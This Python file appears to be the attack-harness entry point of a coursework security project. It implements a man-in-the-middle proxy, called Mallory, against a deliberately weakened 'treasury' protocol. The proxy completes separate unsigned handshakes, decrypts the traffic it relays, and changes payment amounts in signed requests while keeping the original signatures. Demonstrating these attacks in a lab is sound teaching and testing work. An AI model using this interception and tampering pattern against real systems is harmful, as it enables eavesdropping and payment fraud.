
"""Attack harness entry point.

Mandatory: A1 and A5 demonstrations.

Task 1.11:
    python -m treasury.mallory --attack replay-frame [--frame 0]
    python -m treasury.mallory --attack change-frame [--frame 0]
"""

import argparse
import socket
import threading

from .config import (
    HOST,
    MALLORY_PORT,
    SERVER_PORT,
    SOCKET_TIMEOUT_SECONDS,
    validate_group,
    WEAKNESS_NAMES,
)
from .cli import member_names
from .frame_replay import FRAME_ATTACKS, run as run_frame_attack
from .logging_utils import get_logger
from .framing import recv_frame, recv_json, send_frame, send_json
from .handshake import member_handshake, server_handshake, HandshakeError
from .channel import open_channel
from .certificates import load_certificate
from .keys import load_founder_public_key


def stop_writing(sock):
    """Tell the other side that no more data will be sent."""
    try:
        sock.shutdown(socket.SHUT_WR)
    except OSError:
        pass


def modify_signed_request(message, log):
    """Change a signed request but keep its original signature."""
    if not isinstance(message, dict) or message.get("type") != "request":
        return message

    request = message.get("request")
    if not isinstance(request, dict):
        return message

    body = request.get("body")
    if not isinstance(body, dict):
        return message

    changed_body = dict(body)

    if isinstance(changed_body.get("amount"), (int, float)):
        changed_body["amount"] += 1
    else:
        changed_body["mallory_modified"] = True

    changed_request = dict(request)
    changed_request["body"] = changed_body

    changed_message = dict(message)
    changed_message["request"] = changed_request

    log.warning("A1: intercepted M1's signed request")
    log.warning("A1: original request: %s", request)
    log.warning("A1: modified request: %s", changed_request)
    log.warning("A1: original signature was kept unchanged")

    return changed_message


def forward_member_to_server(member_channel, server_channel, server_sock, log):
    """Read messages from M1, inspect them, and forward them to the server."""
    try:
        while True:
            message = member_channel.recv()

            if message is None:
                break

            log.info("M1 -> Mallory (readable): %s", message)

            message = modify_signed_request(message, log)
            server_channel.send(message)

    except Exception as exc:
        log.warning("M1-to-server forwarding ended: %s", exc)

    finally:
        stop_writing(server_sock)


def forward_server_to_member(server_channel, member_channel, member_sock, log):
    """Read server replies and forward them to M1."""
    try:
        while True:
            message = server_channel.recv()

            if message is None:
                break

            log.info("server -> Mallory (readable): %s", message)
            member_channel.send(message)

    except Exception as exc:
        log.warning("Server-to-M1 forwarding ended: %s", exc)

    finally:
        stop_writing(member_sock)


def handle_a1_connection(member_sock, args, log, server_certificate, founder_key):
    server_sock = None
    member_result = None
    server_result = None

    try:
        member_sock.settimeout(SOCKET_TIMEOUT_SECONDS)

        server_sock = socket.create_connection(
            (args.host, args.server_port),
            timeout=SOCKET_TIMEOUT_SECONDS
        )
        server_sock.settimeout(SOCKET_TIMEOUT_SECONDS)

        log.info("M1 connected to Mallory")
        log.info("Mallory connected separately to the real server")

        # Handshake 1: Mallory acts as the server to M1.
        # The real server certificate is presented, but no signature is sent.
        member_result = server_handshake(
            lambda value: send_json(member_sock, value),
            lambda: recv_json(member_sock),
            None,
            server_certificate,
            founder_key,
            log=log,
            signed=False,
            member_names=member_names(args.n)
        )

        log.warning("A1: Mallory completed the unsigned handshake with M1")

        # Handshake 2: Mallory acts as M1 to the real server.
        # M1's public certificate is used, but no member signature is sent.
        m1_certificate = load_certificate(member_result.member_name)

        server_result = member_handshake(
            lambda value: send_json(server_sock, value),
            lambda: recv_json(server_sock),
            member_result.member_name,
            None,
            m1_certificate,
            founder_key,
            log=log,
            signed=False
        )

        log.warning("A1: Mallory completed a separate unsigned handshake with the server")

        # Handshakes are complete. The two sides now have different ECDH secrets.
        # Mallory opens one channel on each connection.
        member_channel = open_channel(
            member_result,
            "server",
            lambda data: send_frame(member_sock, data),
            lambda: recv_frame(member_sock),
            log=log,
            encrypt=True
        )

        server_channel = open_channel(
            server_result,
            "member",
            lambda data: send_frame(server_sock, data),
            lambda: recv_frame(server_sock),
            log=log,
            encrypt=True
        )

        # The handshake timeouts should not interrupt an otherwise idle channel.
        member_sock.settimeout(None)
        server_sock.settimeout(None)

        log.warning(
            "A1: Mallory can decrypt messages on both separate channels"
        )

        thread_to_server = threading.Thread(
            target=forward_member_to_server,
            args=(member_channel, server_channel, server_sock, log),
            daemon=True
        )

        thread_to_member = threading.Thread(
            target=forward_server_to_member,
            args=(server_channel, member_channel, member_sock, log),
            daemon=True
        )

        thread_to_server.start()
        thread_to_member.start()

        thread_to_server.join()
        thread_to_member.join()

    except HandshakeError as exc:
        log.warning("A1 handshake failed: %s", exc)

    except Exception as exc:
        log.warning("A1 connection ended: %s", exc)

    finally:
        for sock in (member_sock, server_sock):
            if sock is not None:
                try:
                    sock.shutdown(socket.SHUT_RDWR)
                except OSError:
                    pass
                try:
                    sock.close()
                except OSError:
                    pass

        if member_result is not None:
            member_result.erase()

        if server_result is not None:
            server_result.erase()


def run_a1(args, log):
    if args.weak != "unsigned-handshake":
        raise ValueError("A1 requires --weak unsigned-handshake")

    server_certificate = load_certificate("server")
    founder_key = load_founder_public_key()

    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as listener:
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        listener.bind((args.host, args.listen_port))
        listener.listen()
        listener.settimeout(1)

        log.warning(
            "A1 Mallory proxy listening on %s:%d",
            args.host,
            args.listen_port
        )
        log.info(
            "Forwarding connections to the server at %s:%d",
            args.host,
            args.server_port
        )

        try:
            while True:
                try:
                    member_sock, address = listener.accept()
                except socket.timeout:
                    continue

                log.info("Incoming connection from %s", address)

                threading.Thread(
                    target=handle_a1_connection,
                    args=(
                        member_sock,
                        args,
                        log,
                        server_certificate,
                        founder_key
                    ),
                    daemon=True
                ).start()

        except KeyboardInterrupt:
            log.info("Mallory proxy stopped")


def main():
    parser = argparse.ArgumentParser(description="Treasury attack harness")

    parser.add_argument(
        "--attack",
        required=True,
        choices=["A1", "A2", "A3", "A4", "A5", "A6", "A7", *FRAME_ATTACKS]
    )

    parser.add_argument(
        "--weak",
        choices=sorted(WEAKNESS_NAMES),
        default=None,
        help="required for A1-A7"
    )

    parser.add_argument("--frame", type=int, default=0)
    parser.add_argument("--host", default=HOST)
    parser.add_argument("--listen-port", type=int, default=MALLORY_PORT)
    parser.add_argument("--server-port", type=int, default=SERVER_PORT)
    parser.add_argument("--n", type=int, default=5)

    args = parser.parse_args()

    if args.attack.startswith("A") and args.weak is None:
        parser.error("--weak is required for attacks A1-A7")

    if args.frame < 0:
        parser.error("--frame must be 0 or more")

    if args.attack == "A1" and args.weak != "unsigned-handshake":
        parser.error("A1 requires --weak unsigned-handshake")

    validate_group()
    log = get_logger("mallory")

    if args.attack in FRAME_ATTACKS:
        run_frame_attack(
            args.attack,
            args.frame,
            log,
            listen_port=args.listen_port,
            server_port=args.server_port,
            host=args.host
        )
        return

    if args.attack == "A1":
        run_a1(args, log)
        return

    log.info("Selected %s using weakness %s", args.attack, args.weak)
    log.info("This attack has not been implemented yet.")


if __name__ == "__main__":
    main()
